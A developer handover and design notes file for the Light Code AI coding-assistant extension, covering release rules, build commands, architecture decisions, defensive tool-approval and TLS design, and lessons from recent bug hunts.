- **Hosts without an editor edit in the panel** (`FileEditor.tsx`, `HostUi.editsInPanel`, 0.165.0, asked
  for: "not able to edit things like standing instruction with in fire code"). `handleOpenManagedFile` is the
  one choke point for every Open button and the standing-instructions button; with `editsInPanel` it posts
  `editorFile` (content with `
` endings, the file's mtime) instead of `openFile`, which there only pasted
  the text into the chat. `saveEditorFile` re-confines to `managedRoots()` (the same list the open uses -
  one owner), refuses when the mtime moved since opening, restores CRLF if the file was mostly CRLF, and
  writes through `writeFileAtomically`. Admin-only on a shared server by the `save*` rule.
  `panelEditor.test.ts` drives a running server: an edit lands, a stale save is refused, an outside path is.
- **Copying a reply writes clean document HTML** (`richCopy.ts`, 0.164.0, asked for: paste into Word,
  OneNote, a wiki or email "in the same format"). A browser's own copy carries the theme (white text that
  vanishes on a white page) and drops stylesheet table borders, so the rendered reply is walked and
  rewritten with neutral inline styles. Rendered elements say what they are with `data-copy` where the tag
  does not (headings and quotes are styled `div`s; a code block's header is `skip`). One document-level
  `copy` listener handles Ctrl+C on any selection touching `[data-copy-root]`; each reply has a Copy button
  (`copyRich`, with an `execCommand` fallback for embedded browsers). **Style values go inside
  `style="…"`, so they may not contain a double quote** - `"Courier New"` did, and broke the attribute.
- **The Markdown parser lives in core** (`markdown/parse.ts`, re-exported by `ui/src/markdown.ts`), because
  Confluence pages are written from it too (`markdown/confluence.ts`, `confluence_write_page`'s `markdown`):
  headings, tables with a header row, the code macro (only its own language names - an unknown one is an
  error on the page, so it falls back to plain), CDATA with `]]>` split. One reading of Markdown for both.
- **A link in a reply is `target="_blank"`** (`MarkdownView.tsx`, 0.164.0). Each host turns a new-window
  request into the right thing: VS Code opens externally, Fire Code's `with_new_window_req_handler` and the
  JetBrains plugin's `onBeforePopup` hand http(s) and mailto to the default browser or mail app, a browser
  opens a tab. Without it the click navigated the chat's own frame: in Fire Code the site refused to be
  framed ("content is blocked"), in the browser host the chat page was replaced.
- **Every change updates Light Code's own help and, when settings change, export/import.** The
  handbook (`help/topics.ts`) is what `light_code_help` repeats to users as fact, so a feature it does
  not describe — or describes as it used to be — is answered wrongly. Add the questions people would
  ask to `help/topics.test.ts`'s ranking table. Any new or moved setting must be reachable through
  `config/share.ts` (a section, or `NEVER_SHARED` with the reason) and through the host's import —
  including per-project values under `workspaces`, which need writing back to the open project, not
  to global settings. Standing instruction from the user (2026-10-01); it is part of done, not a
  follow-up.

- **Build only a package that has changes** (2026-10-03, "going forward"). A Fire Code-only change
  rebuilds Fire Code alone; a change in packages/core or packages/ui reaches every package, since each
  bundles them or packs the host. Those still ship everywhere, per the next rule.
  **Help text alone is not a reason to rebuild** (user, 2026-10-27): when a change is for Fire Code only and its
  one touch of core is the handbook (`help/topics.ts`) describing it, build and publish **Fire Code alone**; the
  help text reaches VS Code, the Node host and JetBrains with their next real change. A VS Code user cannot use a
  Fire Code dashboard feature, so a new VSIX for its paragraph of help is churn. (Fire Code packs the host, so its
  own copy of the help is current.)
- **The JetBrains plugin is built only when the user asks** (user, 2026-10-27). An ordinary release builds VS Code, the
  Node host and Fire Code; the plugin is not built, bumped or reported as missing. When asked, bump it then and build.
- **Building the JetBrains plugin here**: Gradle 8.10.2 and Temurin JDK 17 are kept in
  `%LOCALAPPDATA%\light-code-buildtools` (not on PATH, not in Temp - a copy there was cleaned out and failed
  silently). PowerShell: `$env:JAVA_HOME = "$env:LOCALAPPDATA\light-code-buildtools\jdk-17.0.20.1+1"`, then
  `& "$env:LOCALAPPDATA\light-code-buildtools\gradle-8.10.2\bin\gradle.bat" buildPlugin --offline` in `apps/intellij`,
  after the host is built (it packs `apps/host/dist/cli.cjs`).
- **Every enhancement and fix ships in every package, every time.** Standing instruction from
  the user (2026-10-02, "always"): the VS Code extension, the Node host and the JetBrains plugin are
  built from the same commit for each release, so none of them is behind. **Fire Code is the
  fourth** (2026-10-03): it packs the host exactly as the plugin does (`apps/sun/scripts/build.mjs`). The features live in
  `packages/core` and `packages/ui`, shared by the extension and the host; the plugin is a panel and
  a launcher, so it **packs the host built from that commit** (`host/light-code.cjs`, by
  `build.gradle.kts`, which refuses to build without it) and runs it with `node` by default. It used
  to run `@latest` from npm, which left IntelliJ and PyCharm a release behind until npm was
  published. Build order: core and ui, then the host, then the plugin. Each package keeps its own
  version number and gets a new one whenever it is rebuilt with newer contents — matching *content*
  was the ask, not matching numbers. A change that only one host can have (the debug-session tool,
  say) is the exception, and says so where it is made.
- **Versions: bump for every build that is handed over, and skip 66.** Never rebuild a VSIX, npm
  package or plugin under a number that already left the machine — two different files with one
  version cannot be told apart once installed. The user dislikes the number 66; when a bump would
  land on it (in any manifest), go one further. (Standing preferences from the user, recorded here
  so they travel with the source to machines where the assistant's own memory does not.)

### Commands

```bash
pnpm install --ignore-scripts   # --ignore-scripts is deliberate; see invariant 4
pnpm build
pnpm test
pnpm lint
pnpm typecheck
pnpm package                    # produces .vsix
```

CI matrix includes `windows-latest` from the first commit, plus a network-isolated job
proving a full session works with no route to the internet.

---

## 18. Where we deliberately differ from Roo

Record the reason, not just the difference.

| Difference | Reason |
|---|---|
| Greenfield, not a fork | Roo is archived; no upstream fixes. Minimalism is the product. |
| Deterministic matching, no fuzzy threshold | Roo's Levenshtein matcher produced both false rejections and silent-misapply risk. |
| One wire adapter in v1 (all three from Phase 7) | Gateway fronting is the deployment; avoids auditing SDKs for hidden endpoints. Anthropic and Gemini landed in Phase 7, still hand-written over `HttpClient` rather than via their SDKs, for the same reason. |
| `@` mentions resolved host-side, not as a tool | The user named the path, so there is nothing for the model to decide and nothing to approve. Confinement and the deny list still apply, because the path is user-typed text rather than a capability. |
| Exact-match command allowlist, no patterns | Pattern matching requires tokenising PowerShell correctly, and a bug there auto-approves a chained destructive command. Byte-for-byte matching needs no parser, so it is safe on every platform — see §8. |
| No browser tool | Out of scope. Browser access, if wanted, is a user-configured MCP server — not something we ship. |
| ~~No semantic search~~ — **reversed 2026-08-09** | Originally excluded because embeddings conflict with the offline posture. The user overrode it: the deployment context is an organisation with an internal gateway, where an internal vector store and embedding endpoint break nothing, and codebase indexing is a capability Roo shipped and people use. Now Phase 8b — opt-in and disabled by default, so the offline posture holds for anyone who leaves it off. Both original objections survive as constraints rather than blocks; see §12. |
| Three vector backends behind one interface, no vendor SDKs | Invariant 2 sends all egress through core's `HttpClient`, and the OpenSearch/Qdrant/Chroma clients each carry their own HTTP stack. All three databases are plain REST, so thin hand-written clients are the required design, not a workaround. |
| Dynamic Python tools + skills | New capability Roo did not have. |
| Scheduled prompts, read-only by default | New capability Roo did not have. Unattended runs have nobody to approve anything, so they get a restricted mode rather than inheriting auto-approve — Phase 9b. Since 2026-09-01 a run may always *discover* (`search_docs`, `call_tool`, `read_tool_result`), because none of those reaches the workspace, the network or a process — and a hit it may not call is marked as such rather than hidden. Note a granted tool is advertised to a run directly, even one that is `dispatchOnly` in the chat: the schedule's registry is built fresh from the allowlist. |

---

## 19. Status

Update this section every session.

**`wireChatBridge` lives in `packages/core/src/host/`, not in a host.** It was in
`apps/vscode` and imported `vscode` directly, which meant the Node host had to fork or move
1,800 lines — the plan's own words: if the port needs changes in core, that is a bug in the
Phase 1 interfaces. The coupling turned out to be 14 call sites, nearly all dialogs and
toasts, now `HostUi`. **Its contract is that no method may be load-bearing:** a browser has
no native picker, so `showOpenDialog` returns `undefined` — indistinguishable from a cancel —
and every path field stays typeable. That is why the Browse buttons were built as an
addition to the text input rather than a replacement for it.

### Seats are decided from evidence, never from a model's name (0.82.0)

`agents/seats.ts` says which of the five assessment probes speaks to which seat, and the Agents
tab shows it beside the answers. The argument is `expert/assessment.ts`'s own, one step on: ranking
two models for the reviewer seat from their names is a recall question about training data that may
predate the release, describe a different quantisation, or be about a similarly-named model — it
reads authoritatively and is unfalsifiable, and says nothing about the gateway in front of it.
**The expert seat is deliberately unpredicted**; planning across files is the whole of what it does
and no short probe stands in for it, so what it needs is stated instead.

Three structural faults were in the way, and the shape of each is worth keeping:

- **Grading ran through the Claude command line only**, which made the whole feature unreachable
  for anybody whose expert is a profile — the deployment this product is *for*. It goes through
  whoever holds the expert seat now. A capability wired to one implementation of a role that has
  since become configurable is a recurring shape here; §14 records the same thing about `ask_expert`.
- **It was nested inside the budget panel**, hidden whenever no seat is held by Claude. Cost and
  fitness are different questions and only one of them is about Claude. **A feature reachable only
  through a panel gated on something unrelated is the same as absent** — the `always: true` skill
  flag and the per-project override each shipped that way once.
- **One assessment slot, so assessing the second model destroyed the evidence about the first** —
  and comparing is the entire question somebody with several models has.

`expert/assessments.ts` owns both config shapes (the legacy single `assessment` and the
`assessments` list) so nothing reads either directly, and `assessmentWiring.test.ts` reads
`bridge.ts` and fails on a direct read — the `config/retrieval.test.ts` pattern, for the same
reason: a decision that never reaches its owner is invisible to any test of the owner.

**Budget controls are absent, not zeroed, where nothing is metered.** Only a Claude consultation
reports a price, so with no Claude seat every control in that section would be a cap over a number
that stays at zero, which is worse than no cap because it is believed. Same rule as §14's refusal
to render the CLI's cost machinery zeroed on the Node host.

**Guard found while wiring it:** `loadSettings` now resolves the active profile, and
`resolveActiveProfile` *throws* when none is configured. Unguarded, a fresh install — the one state
where nothing is set up — could not open its own settings. Caught by `apps/host` tests, and only
after a rebuild: **the host bundles core's `dist`, so an unbuilt change runs as the old code** and
the first run reported a failure that the source had already fixed.

**Current phase:** **Shipped and in daily use**, which is now where most changes come from. Published to the Visual Studio Marketplace by manual upload — the Azure
DevOps org creation demanded an Azure subscription, so `VSCE_PAT` does not exist and the Release
workflow has never run. **0.118.0 is live as of 2026-09-26**, queried from the gallery — this paragraph said 0.104.0
until then, stale again. The local manifest is **0.133.0**, packaged and smoke-tested at
`apps/vscode/light-code-vscode-0.123.0.vsix`, unpublished.

**Indexing lag is real and looks exactly like a failed upload.** 0.79.1 was uploaded and the
gallery still returned 0.73.0 when queried minutes later; it appeared a few hours on. The same
thing happened to 0.10.0 on 2026-08-13 and was recorded then as not having appeared. Neither time
was anything wrong. Wait and query again before concluding an upload failed — and do not record
"not published" as a fact on one query.

Every previous edition of this paragraph was stale, several of them by many releases, and each
was repeated to the user as fact. Query the gallery.

Also on npm: `@chosengeneration/light-code` (the Node host, §14). **0.80.1 is live as of
2026-09-21**, queried from the registry. The local manifest is **0.91.0**, built and smoke-tested
(`pnpm smoke:npm`), unpublished. The bare name
`light-code` belongs to an unrelated package, hence the scope. **Publishing automation is not wanted** — the user decided against it
on 2026-08-19 and manual upload stays, for both registries. **Reversed for npm on 2026-12-10**: build, then publish
to npm automatically (`scripts\publish-npm.bat`), with an access token stored in the user's own `~/.npmrc` - never in
the repository. The Marketplace stays manual.

**Check the gallery rather than this file before claiming a published version** — the query is
`POST https://marketplace.visualstudio.com/_apis/public/gallery/extensionquery` with
`filterType 7` and the extension id. This paragraph was stale for several versions and got
repeated as fact.

Since release, driven by real use: 0.1.1 (VS Code floor lowered to
1.84), 0.1.2 (CA file and skip-verify for any profile; Qwen/Gemma; inline capability
overrides; screenshot paste), 0.2.0 (profile selector, Claude CLI expert, model
self-identification), 0.3.0 (reasoning traces, expert markers, icons, composer layout),
0.3.1 (an explicit request to consult the expert now wins over the frugality guidance),
0.4.0 (changelog).

**Next:** publish the pending versions — extension 0.105.0, host 0.91.0 — and keep working from
what real use reports. The plan phases are done; changes now come from daily use.

**`git push` had not run for 97 commits** when it was finally noticed on 2026-08-31. Nothing was
lost, but everything built since `7a04504` existed only on one machine for weeks. Push at the end
of a session.

**TLS material is configured once, globally (added mid-Phase-8b, from the corporate
deployment).** There were four places to put a CA — top-level `certDir`, a profile's `tls`,
the Apigee auth block's `certs`, and an OpenSearch connection — which is not flexibility but
three chances to miss one. A `tls` block now sits at the top level (user-scope only,
invariant 5: a workspace able to add a trusted root could intercept the gateway
undetectably), and `platform/connectionTls.ts` is the single resolver every connection goes
through. Three merge rules, each chosen against a concrete failure:
- **CAs accumulate.** A CA on one connection must not cost the user the corporate root that
  makes every *other* connection work.
- **Client identity is taken as a unit.** A connection naming its own `certFile` supplies
  the whole pair, so it can never end up with one side's certificate and the other's key —
  a handshake failure whose message points at neither file the user edited.
- **`rejectUnauthorized` is most-specific-wins in both directions**, so a connection can
  re-enable verification that was switched off globally. An override that only ever loosens
  is not an override.

**A client certificate is offered globally too, and that is a real decision, not a
convenience.** It is a credential: presenting it identifies you to whatever you connect to.
But a corporate machine genuinely has one machine certificate for all internal services, and
every host here is one the user configured. So it applies by default, any connection can
replace it, and `useGlobalClientCertificate: false` withholds it from one endpoint. Paths the
resolver reads are reported back and join the tool deny list (invariant 6) — a globally
configured key is exactly as readable as a per-profile one. Settings → **Network** is a new
tab, and it also exposes `certDir`, which until now was hand-edit only.

**Phase 9 part one done — Python tools are wired and visible (0.8.2).** `uv` detection, a
shared venv, a persistent JSON-RPC worker, the hash-pinned registry, `create_python_tool` /
`update_python_tool` / `delete_python_tool`, and a Python tab. Off by default.
- **The registry is the security boundary, not the approval prompt.** Approval records a hash
  of the exact source shown in the diff; a file whose hash no longer matches is refused and
  reported. A `.py` with no registry entry never loads at all — the tools directory is inside
  the workspace so changes get code-reviewed, which also means a cloned repo can contain one.
- **A created tool becomes callable on the *next* message, not later in the same turn**, and
  the success message says so. Tool definitions must stay byte-stable for a whole turn or the
  prompt-cache prefix dies (§12) — so the alternative was not "available sooner", it was
  "cache invalidated on every tool creation".
- **The worker source is inlined into the bundle** and written to disk at runtime.
  `scripts/generate-python-worker.mjs` generates it from `worker/main.py`, and a test fails if
  they drift. esbuild does not copy `.py`, and resolving a path relative to the bundle is
  exactly what shipped a dead VSIX once.
- Verified against real Python 3.13 and uv 0.11 end to end: create → approve → call → edit
  outside → refused. Also: syntax error returns a traceback and rolls the file back, a hang is
  killed at its budget with no orphan interpreter, and `minimalPythonEnv` is an allowlist that
  a test proves excludes five planted key-shaped variables.
- **`confine` takes (requestedPath, root), and the path must be absolute.** Passing a bare
  filename resolved it against the process CWD — caught only by running it, since the unit
  tests covered the registry rather than the tool wrapper.

**Not built yet in Phase 9:** skills (markdown with frontmatter, name+description into the
prompt, bodies via `read_file`). And **the Python tab has never been opened in a real
Extension Host** — the whole path was driven from a script.

**Phase 9 complete (0.10.0): Python tools and skills.** On top of the worker and registry:
create/update/delete tools, the Python tab, project-venv reuse, PEP 723 dependency
installation, and skills.
- **The project's own virtualenv is preferred over creating one**, detected from `pyvenv.cfg`
  (`uv =` marks a uv-created env). That is where a team's *internal libraries already live*;
  a private venv is empty, and a tool importing a company package would fail in a way that
  looks like a Light Code bug rather than a missing install. The tradeoff — tool dependencies
  install into the user's project — is stated in the tab, not hidden.
- **PEP 723 dependencies were declared but never installed.** The model was told to write them
  and nothing acted on it, so a tool needing a library died on an `ImportError` from inside
  the worker. They now install *before* validation, so the failure names the package and the
  index. `python.indexUrl` points at an internal mirror; `offline` refuses the network.
- **Skills are the answer to "teach it about our internal libraries".** Markdown in
  `.lightcode/skills/`, only name+description in the prompt, bodies via `read_file` — no
  `load_skill` tool, exactly as §13 says. The *maintaining* half is prompt guidance: offer
  when the user explains something durable, ask first, check the list before duplicating, and
  offer to correct a skill when something contradicts it, because a stale skill is worse than
  a missing one.
- Skills load once per turn before the prompt is built and are then fixed, like tool
  definitions and for the same cache reason (§12). Load order is sorted for that reason too.

**The `VectorStore` seam exists now (2026-08-14), and it is two interfaces rather than one.**
That is not tidiness: the read/write split between `OpenSearchClient` and
`OpenSearchIndexWriter` is a security property — the object a tool receives has no write
method to call — and a single `VectorStore` interface would have handed `search_codebase` an
`upsert`. So `VectorSearcher` is what tools get, `VectorIndexWriter` is what the indexer gets,
and `rag/vectorStoreFactory.ts` builds them through **separate functions** so no caller
wanting a read can reach a write.
- **`search_docs` (the raw-DSL OpenSearch tool, `search_opensearch`) stays outside the seam.**
  Querying the organisation's existing indexes has no Qdrant or Chroma counterpart, and
  forcing it through a neutral interface means inventing a query language and translating it —
  which §11 names as a silent-failure source. It is offered only when the active store is
  OpenSearch, so a future backend means the tool is *absent*, not present and broken.
- Adding Qdrant is now: an adapter, a `case` in the factory, and a string in
  `vectorStoreKindSchema`. The compiler names the third if you forget it.
- The kNN request body moved out of `search_codebase` into the adapter. It was the one
  OpenSearch-shaped thing in a tool, and it had **no test coverage at all** before this.

**Vector-store backends: sequencing decided 2026-08-13.** The user reconfirmed wanting Qdrant
and Chroma as alternatives to OpenSearch, for codebase indexing *and* potentially for skills.
Agreed order: **verify OpenSearch against a real cluster first, then build the `VectorStore`
seam and Qdrant, then decide about skills.** This is the plan's own argument — three backends
built before one is validated is how all three end up mediocre.
**Note the seam does not exist yet.** The plan assumed a `VectorStore` interface was keeping
the option open; it is not — `rag/opensearch/*` is concrete and `vectorStoreSchema.kind` is
`z.literal('opensearch')`. Adding Qdrant therefore starts with extracting that abstraction.

---

## The walkthrough is generated, not written (2026-08-20)

`contributes.walkthroughs` in `apps/vscode/package.json` is **produced**, and its diagrams come
from `scripts/generate-walkthrough-art.mjs`. Three things about it are load-bearing:

- **A step about a tab must be able to open that tab.** `lightCode.openSettings` takes a tab id;
  the description carries `[Open the X tab](command:lightCode.openSettings?%5B%22x%22%5D)`. This is
  the difference between a tour and a document, and `walkthrough.test.ts` asserts it for all eleven
  tabs. The command is hidden from the palette — it is useless without its argument.
- **The message is held until the webview is live.** `reveal` returns long before React mounts, so
  `WebviewTransport.postWhenLive` keeps one navigation and flushes it on the first *inbound*
  message, which proves the script is running. Only navigation may be held this way; holding state
  would deliver something stale to a view that has since rebuilt itself from the host.
- **The diagram spec is a copy of the UI's field names.** When a tab gains a setting, add a row in
  the generator. A diagram that omits a field teaches that the panel is smaller than it is.

The guide button lives in the **chat header**, not in Settings — help reachable only after you have
navigated is help for people who no longer need it.

`SettingsNavigation.test.tsx` renders all eleven tabs with nothing configured. That path barely
existed before: the walkthrough now sends people directly into tabs they have never opened, and
four of them threw on a missing array when it was first written.

---

## SESSION HANDOVER — 2026-09-01, read this first

**Marketplace 0.36.1, npm 0.12.1** (queried 2026-08-31). Local manifests **0.41.0** and
**0.17.0**, built and unpublished; the artifact is `apps/vscode/light-code-vscode-0.41.0.vsix`.
`main` is clean and pushed. **1420 tests**, 1 skipped.

### A UI lesson worth not repeating

**Do not paint over a text input.** Mention highlighting was built as a coloured copy of the text
behind a textarea with transparent glyphs — the standard trick — and it broke typing: the caret
sat behind the last character. Two independently laid-out layers cannot be relied on to agree to
the pixel across fonts and zoom, **and nothing automated in this repo can see that they have
stopped agreeing.** The replacement puts the highlight *outside* the input, as chips under it.
Where a feature's correctness is only visible to a human eye, prefer the design that cannot be
wrong over the one that looks better when it happens to work.

### Excel and Outlook are built (§12c)

Decided the same day they were raised: PowerShell/COM in core rather than Python tools, because it
adds no dependency and no bundled bytes — the whole feature is about 25KB in the VSIX. Opt-in, off,
Windows only, user-scope only. §12c has the reasoning and the two traps that each cost a debugging
round. **Outlook's search and read paths have never run against a live mailbox** — that is the
first thing to check when someone has Outlook open.

### The most important thing found this session

**An ordinary save could destroy `config.json`, and the product could not repair itself.** The
user hit it: the expert stopped being detected after a junior assessment, and the JSON had to be repaired
by hand. §15 now carries the rule and the reasoning.

Note the *shape* of the report, because it will recur: three separate-sounding complaints — the
expert gone, approvals asked again, skills missing — were one broken file. **When several
unrelated settings appear to have been forgotten at once, suspect the file, not the features.**

The state of the config afterwards was itself the evidence: whole blocks simply absent,
consistent with settings lost in the corruption rather than never set. **Read the running
system before concluding a feature is broken** — but read it, do not transcribe it here.

### The bug shape that keeps costing the most time

**It happened again on 2026-09-03**, in the same file: two `settings` posts, constructed
separately, already drifted — a theme the user chose was written to disk and reported back as
unset. `settingsMessageFrom()` joins `hostCapabilities()` and `expertMessageFrom()`. **Before
adding a field to any host→UI message, grep for how many places build it.**

A second lesson from the same hunt: the host bundles **core's `dist`**, so a change to
`packages/core/src` that has not been rebuilt runs as the old code in a live probe. `pnpm build`
before probing, or the evidence is about the wrong version.

**One fact declared in two places, which drift.** Two more instances since the last handover:
`retrieval?.dispatcher === true` in two bridge paths where `dispatcherEnabled()` owns the
default, so tools were hidden by one path while their documentation was never indexed by
another. `config/retrieval.test.ts` now reads `bridge.ts` and fails on a direct read of the key.

The fix is always the same: **one owner of a default, one constructor, and pass the whole thing
rather than copying fields.** Where a test can see the shape rather than the behaviour, write it.

### Built this session

- **Config safety** (§15): atomic writes, saves serialised per scope, recovery from the last good
  copy with the damaged file kept aside and the user told. Tested in memory *and* against a real
  filesystem — the in-memory one forces overlap with a delay, which is what actually catches it.
- **`ask_user_form`** (§6b): typed input — string, number, boolean, choice, list — answered as a
  tool result so the turn continues. Not skills-only; the user was explicit about that.
- **Skills as `name/SKILL.md`** (§13), the layout Claude uses. A folder of them was invisible with
  no error to notice.
- **Scheduled runs can discover** (§9b additions in `schedule/types.ts`): `search_docs`,
  `call_tool` and `read_tool_result` are always available, because none of them reaches the
  workspace, the network or a process. `search_docs` marks a hit the run may not call, so it
  reports what it needed instead of spending a step being refused.
  **A correction worth keeping**, because it was asserted before it was measured: `call_tool` was
  claimed to fix a schedule being unable to invoke a granted MCP tool. It does not — a schedule
  registers its granted tools *plainly*, so they are advertised to the run directly even when
  they are `dispatchOnly` in the chat. `call_tool` only makes `search_docs`'s own "call it with"
  instruction work. `schedule/discovery.test.ts` now pins the real behaviour.
- **Junior mode reports what it has avoided** (§12b): three windows, every figure a floor with
  its derivation on the page. The temptation here was a large persuasive number; the reason it
  is not one is written into `expert/savings.ts` and should stay written down.
- **The `@` picker ranks instead of truncating.** It asked the file index for thirty and showed
  those thirty, so truncation chose rather than the query. `context/mentionRanking.ts`.
- **Mentions are coloured in the composer** — a highlight layer behind the textarea, sharing one
  layout constant, because the two only line up while they agree exactly.
- **Approvals are matched however the workspace path is spelled.** Windows hands back `d:\x` and
  `D:\x`; a JSON key is exact, so "always allow" was silently forgotten. §16's rule reaching the
  one place that stored a path as a key rather than comparing it.
- **`filesystem.excludeFromMentions`**, defaulting to the usual build and virtualenv folders. The
  original bug: a non-null `exclude` **replaces** `files.exclude` rather than adding to it.
- **The documentation index is reachable from the MCP tab**, where you are when you add a server.

### Answers to standing questions, so they are not re-derived

- **Scheduled runs get skills**, and since this session can *search* for them too — except when
  the schedule named an `allowedSkills` set, where listing is how that choice is honoured.
- **A shared vector index across a team is workable.** Indexed paths are workspace-*relative*, so
  different drive letters are not the obstacle. What is: `codebaseIndexName()` hashes the absolute
  path (set `embedder.indexName` on both machines), the embedding model and width must match, and
  manifests are per user so the second person re-embeds. The user withdrew the request believing
  paths made it impossible — they do not.
- **MCP tool documentation is indexed**, and reindexes on connect, disconnect and
  `tools/list_changed`, debounced and fingerprinted.
- **The 25-step cap counts steps since the user last said something**, not steps since the turn
  began. Replying "continue" grants a fresh 25, and so does typing *while the turn is running* —
  the cap exists to stop a model looping unattended, and somebody typing is direct evidence that
  this is not that situation. A model cannot produce a user message, so each reset costs a person
  a keystroke and the cap cannot be gamed. An **answered** `ask_user_form` resets it too, bounded
  at five per turn because there the *model* chooses when to ask; a **dismissed** one does not,
  since declining to answer is not somebody redirecting the work. `agent/stepBudget.test.ts`.
- **Python-tool creation and skill writing always ask**, whatever is auto-approved
  (`ALWAYS_ASK_TOOLS`). Being asked repeatedly for *those* is by design, not a bug.

### Still not done

`MANUAL_VERIFICATION.md` is still largely unrun and is still the oldest debt. Both registries are
behind. Admin UI for shared profiles is still reserved with no handler. No render test for
`ReviewsTab`. And the standing warning holds: **most of this has never been rendered in a real
Extension Host** — jsdom proves behaviour, not appearance. The two most likely to look wrong are
the form and the composer highlight layer: the highlight is two stacked layers that must align
exactly, and nothing automated can see whether they do.

---

## Previous handover — 2026-08-31, superseded above

**Marketplace 0.36.1** (published 2026-08-27), **npm 0.12.1** — both queried 2026-08-31, not
inferred. This session versioned **0.37.0** (extension) and **0.13.0** (host) and packaged
`apps/vscode/light-code-vscode-0.37.0.vsix` (universal, six ripgrep binaries, smoke test green).
Neither is published. `main` is clean. **1323 tests**, 1 skipped.

### The bug shape that has now cost this project more time than any other

**One fact declared in two places, which drift.** Four instances this session, three of them
found only because the user said the feature did nothing:

- Two `settings` posts built the capability list separately, so `--guide` reached one host and
  not the other. Fixed with a shared `hostCapabilities()`.
- Two `expert` messages were constructed separately, so measured pricing reached the success
  path and not the failure path. Fixed with a shared `expertMessageFrom()`.
- `App.tsx` unpacked the expert message **field by field**, so every field added to the protocol
  was silently dropped on the way to the panel. This is the one that survived three rounds of
  inspection: the host was correct, the protocol was correct, and the UI was quietly discarding
  the answer. Fixed by assigning the whole message.
- Two dispatcher checks read `retrieval?.dispatcher === true` instead of `dispatcherEnabled()`.
  Both were written while the default was off and became wrong when it flipped — tools hidden by
  one path, documentation never indexed by another. **This is the answer to "sometimes I have to
  tell it which tool to use."**

The general fix is the same every time: **one constructor, one owner of a default, and pass the
whole thing rather than copying fields.** Where a test can see the shape rather than the
behaviour, write that test — `config/retrieval.test.ts` reads `bridge.ts` and fails on a direct
read of the key, because a decision that never reaches its owner is invisible to any test of the
owner.

### Never put anything from the user's workplace into the repository

**Widened 2026-09-04, at the user's request: do not describe their work at all.** Not where they
use it, not what their deployment reports, not the figures their plan produces, not a plan written
for their employer. Bug reports are recorded as "reported from real use" and nothing more; a
measurement is recorded as a reason to measure, never as a number to rely on.

The product's own positioning — that it targets an organisation with an internal gateway, mutual
TLS, and an internal package index — is design rationale from Phase 0 and stays. That is what the
software is *for*, and it predates any particular user. The line is between describing the product
and describing a person's job.

A screenshot was shared to report a bug, and two internal job names from its
terminal output ended up in a test fixture (0.45.0), because they were realistic and to hand.
That is committed, pushed and permanent — and a plausible-looking name is exactly the kind of
detail nobody thinks to check later. They have been replaced with invented ones.

**Nothing from a screenshot, log or transcript of the user's work goes into a file here.** Not a
hostname, not a gateway URL, not a person, not a distribution list, not a job or system name.
Invent fixtures; realism is worth nothing against the cost of publishing somebody's internal
detail to a public repository.

### The habit that found all of them

**Read the running system.** The user's `config.json` (`retrieval: {dispatcher: true}`, no vector
store, no embedder) explained the tool-selection complaint. The output channel named the layer of
the pricing bug in one line after three rounds of source inspection had not. A stub CLI
(`scratchpad/fakecli/claude.cmd`, emitting the real JSON envelope) proved the cost measurement
without spending the user's credit. Live two-user servers verified the admin split.

### Built since 0.30

- **Multi-user for `apps/host` only** — admin/user URLs, `--admin`, roles, per-user and admin
  session variables with admin precedence, a review queue for tools and skills created by a
  normal user, and shared vs personal provider profiles. §14 has the reasoning. The scope fence
  is the user's and was stated four times: **none of this appears in the VSIX.** It leaked once —
  the programming-provider picker became visible in the extension — and the user caught it.
- **`--guide` opens the operator documentation as a web page**, built into the bundle.
- **The walkthrough is generated and takes you to each tab** (see the section above it).
- **The dispatcher and skill retrieval are on by default**, at the user's request: search for the
  tool first, and find skills the same way.
- **Expert cost is measured here rather than assumed**, with `resumeWorked` so two cold starts
  cannot masquerade as a cheap resume; plus a keep-alive so a long break does not cost a cold
  start. **A plan's own numbers can differ by an order of magnitude from the published rates**,
  which is the entire reason the measurement exists — do not hard-code a ratio anywhere.
- **Three fixes from real use**, all of which read as the feature being broken:
  `@` listed every file in `.venv` (a non-null `exclude` **replaces** `files.exclude` rather than
  adding to it — naming one folder turned off every folder the user had already hidden); a skill
  added by hand did not appear until the panel was reopened (the folders are watched now); and
  the documentation reindex is reachable from the MCP tab, where you are when you add a server.

### Answers to standing questions, so they are not re-derived

- **A shared OpenSearch index across a team is workable**, and the reason to think otherwise is
  wrong: indexed paths are **workspace-relative** (`indexer.ts` stores
  `path.relative(workspaceRoot, absolute)` with `/` separators), so two checkouts at different
  drive letters produce identical stored paths. What actually stands in the way is smaller —
  `codebaseIndexName()` hashes the absolute workspace path, so both people must set
  `embedder.indexName` to the same literal (config-file only today); the embedding model and
  width must match; and manifests stay per user (`index@storeId`), so the second person's
  "Index" re-embeds the whole repo. That converges rather than duplicating, because chunk ids
  derive from the relative path. The user withdrew the request on 2026-08-31 believing paths
  made it impossible; if it comes back, it is a field and a warning, not a project.
- **The 25-step cap is per turn.** `for (let iteration = 0; iteration < maxIterations; ...)` runs
  inside one turn, so replying "continue" grants a fresh 25. `maxIterations` is configurable.
- **The expert does know about tools and skills.** `expert/briefing.ts` sends
  `promptTools + dispatchOnlyTools` and the skill list once per cold session — names and
  one-line descriptions only, never schemas, because forty tools is a few hundred tokens as a
  list and thousands as schemas.
- **MCP tool documentation is indexed**, and reindexes automatically on connect, disconnect and
  `tools/list_changed`, debounced three seconds and fingerprinted.

### Still not done

`MANUAL_VERIFICATION.md` is still largely unrun and is still the oldest debt. Admin UI for shared
profiles is reserved in the protocol (`saveSharedProfile`, `setDefaultProfile`) with no handler.
No render test for `ReviewsTab`. Both pending versions are unpublished. And the standing warning
holds: **most of what has been built in recent sessions has never been rendered in a real
Extension Host** — jsdom proves behaviour, not appearance.

---

## Previous handover — 2026-08-19, superseded above

**Marketplace is on 0.30.0** (queried 2026-08-19). `main` is clean. **1043 tests**, 1 skipped.
Artifact `apps/vscode/light-code-vscode-0.30.0.vsix`.

### The habit that found almost everything this session

**Read the running system's state before changing code.** Four bugs in a row were diagnosed
this way and would not have been found by re-reading source:

- the user's `config.json` showed a schedule firing twice and then stopping — which ruled out
  the logic I had just "fixed" and pointed at the timer's *lifetime*;
- the same file showed a one-minute schedule beside a valid expert block, which is what
  identified the dropped-settings-reply bug;
- and showed `python: absent`, explaining both "tool creation shows a diff" and "my
  always-ask change did nothing" — Python tools were simply off;
- a real Edge-printed PDF disproved three assumptions the parser was built on.

**A correction to a previous commit message.** `fix(test): SearchActivity test used a stale
SearchLogEntry shape` claims the ui `typecheck` task covers different files than `build`. That
is **false** — they are the same command, verified by planting a type error and watching both
catch it. What actually happened is that I skipped `pnpm typecheck` in that round. The gate is
sound; do not go looking for a hole that is not there.

